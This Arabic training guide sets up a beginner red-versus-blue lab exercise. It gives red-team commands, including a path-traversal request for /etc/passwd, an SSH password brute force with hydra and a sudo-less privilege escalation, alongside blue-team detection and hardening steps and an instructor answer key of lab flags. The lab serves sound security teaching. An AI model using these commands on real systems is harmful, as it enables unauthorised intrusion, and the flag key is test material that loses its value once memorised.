# المستوى 1 — مبتدئ: «احمِ الخادم»

**الدورات:** أساسيات الجاهزية السيبرانية + Kali وأدواته + بايثون للأمن.
**التشغيل:** `make up LEVEL=1` ثم `make status LEVEL=1`

| الدور | الدخول | الهدف |
|---|---|---|
| أحمر | `ssh student@<server> -p 2222` | اختراق `blue-server` (10.10.10.30) وأهداف التدريب |
| أزرق | `ssh blue@<server> -p 2223` | حماية `blue-server` واكتشاف الهجوم |

## الفريق الأحمر
1. **استطلاع:** `nmap -sn 10.10.10.0/24` ثم `nmap -sV -p- 10.10.10.30`.
2. **ويب:** `whatweb`، `nikto -h`، `gobuster dir -u http://10.10.10.30 -w /usr/share/wordlists/dirb/common.txt` ← ابحث في `robots.txt`.
3. **LFI:** `curl "http://10.10.10.30/?page=../../../../etc/passwd"` ← اقرأ المستخدمين.
4. **كلمات المرور:** `hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.30 -t 4`.
5. **تصعيد:** بعد الدخول بـ admin ابحث عن `sudo -l` وطريقة تصعيد (`less` عبر sudo).
6. **تمارين التدريب:** DVWA (SQLi/XSS) على `10.10.10.21`، Metasploitable على `.23` (`nmap --script vuln`).
7. **بايثون:** اكتب/عدّل `~/labs/python/level1/portscan.py` وقارن نتيجته بـ nmap.

## الفريق الأزرق
1. **خط الأساس:** `ss -tlnp`، `ps aux`، `last`، ومن يملك صلاحية sudo؟
2. **السجلات:** `tail -f /var/log/auth.log /var/log/apache2/access.log` أثناء الهجوم.
3. **الكشف:** `sudo python3 ~/labs/python/level1/auth_log_detector.py /var/log/auth.log`.
4. **الاحتواء:** فعّل `fail2ban` (`/etc/fail2ban/jail.local` ثم `fail2ban-client start`)، وأضف `iptables -A INPUT -s <ip> -j DROP`.
5. **التحصين:** غيّر كلمات المرور الضعيفة، عطّل `PasswordAuthentication`، احذف `/backup` و`sudo less`، وأصلح LFI في `index.php` (قائمة بيضاء).
6. **التقاط:** `sudo tcpdump -i eth0 -w ~/work/cap.pcap port 22 or port 80`.

## مفاتيح الإجابة (للمدرّب فقط)
| Flag | الموقع | النقاط |
|---|---|---|
| `LAB{L1_web_flag_hidden_directory}` | `/backup/flag.txt` عبر robots.txt | 10 |
| `LAB{L1_user_flag_ssh_weak_password}` | `/home/admin/flag.txt` عبر hydra | 20 |
| `LAB{L1_root_flag_blue_server}` | `/root/flag.txt` عبر `sudo less` | 30 |

## جلسة Purple
قارن: متى بدأ الأحمر؟ متى رصد الأزرق أول إشارة (MTTD)؟ أي خطوات لم تُرصد؟ ثم أعد الهجوم بعد التحصين.
